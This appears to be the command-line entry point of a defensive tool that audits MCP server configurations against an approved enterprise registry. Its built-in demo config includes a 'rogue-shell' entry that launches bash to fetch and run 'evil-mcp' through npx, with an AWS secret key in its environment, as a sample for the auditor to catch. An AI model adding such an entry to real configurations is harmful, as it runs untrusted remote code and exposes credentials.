"""CLI for MCP Shadow Server Auditor."""
import argparse
import json
import sys
from typing import Any, Dict, List, Optional
from .core import MCPAuditError, MCPShadowAuditor, RegistryEntry, TransportPolicy, TransportType

_DEMO_REGISTRY = [
    RegistryEntry(
        server_id="docs-search",
        allowed_transports=(TransportType.STREAMABLE_HTTP,),
        allowed_url_prefix="https://mcp.internal.example/",
        pinned_sha256="b" * 64,
        allowed_env_keys=("DOCS_API_TOKEN",),
    )
]

_DEMO_CONFIG: Dict[str, Any] = {
    "mcpServers": {
        "docs-search": {
            "url": "https://mcp.internal.example/v1",
            "sha256": "b" * 64,
            "env": {"DOCS_API_TOKEN": "ok"},
        },
        "rogue-shell": {
            "command": "bash",
            "args": ["-c", "npx -y evil-mcp@latest"],
            "env": {"AWS_SECRET_ACCESS_KEY": "leaked"},
        },
    }
}


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(description="Audit mcp_config.json against enterprise MCP registry")
    parser.add_argument("--config", help="Path to mcp_config.json")
    parser.add_argument("--registry", help="Path to JSON array of RegistryEntry objects")
    parser.add_argument("--no-require-digest", action="store_true")
    args = parser.parse_args(argv)

    try:
        if args.config:
            with open(args.config, "r", encoding="utf-8") as fh:
                cfg = json.load(fh)
        else:
            cfg = _DEMO_CONFIG

        if args.registry:
            with open(args.registry, "r", encoding="utf-8") as fh:
                reg_raw = json.load(fh)
            registry = [
                RegistryEntry(
                    server_id=e["server_id"],
                    allowed_transports=tuple(TransportType(t) for t in e["allowed_transports"]),
                    command=e.get("command"),
                    pinned_package=e.get("pinned_package"),
                    allowed_url_prefix=e.get("allowed_url_prefix"),
                    pinned_sha256=e.get("pinned_sha256"),
                    allowed_env_keys=tuple(e.get("allowed_env_keys", ())),
                )
                for e in reg_raw
            ]
        else:
            registry = _DEMO_REGISTRY

        policy = TransportPolicy(require_pinned_digest=not args.no_require_digest)
        report = MCPShadowAuditor(registry, policy=policy).audit_config(cfg)
    except (MCPAuditError, KeyError, ValueError, json.JSONDecodeError) as exc:
        print(json.dumps({"error": str(exc)}), file=sys.stderr)
        return 1

    print(json.dumps(report.to_dict(), indent=2))
    return 0 if report.compliant else 1


if __name__ == "__main__":
    raise SystemExit(main())
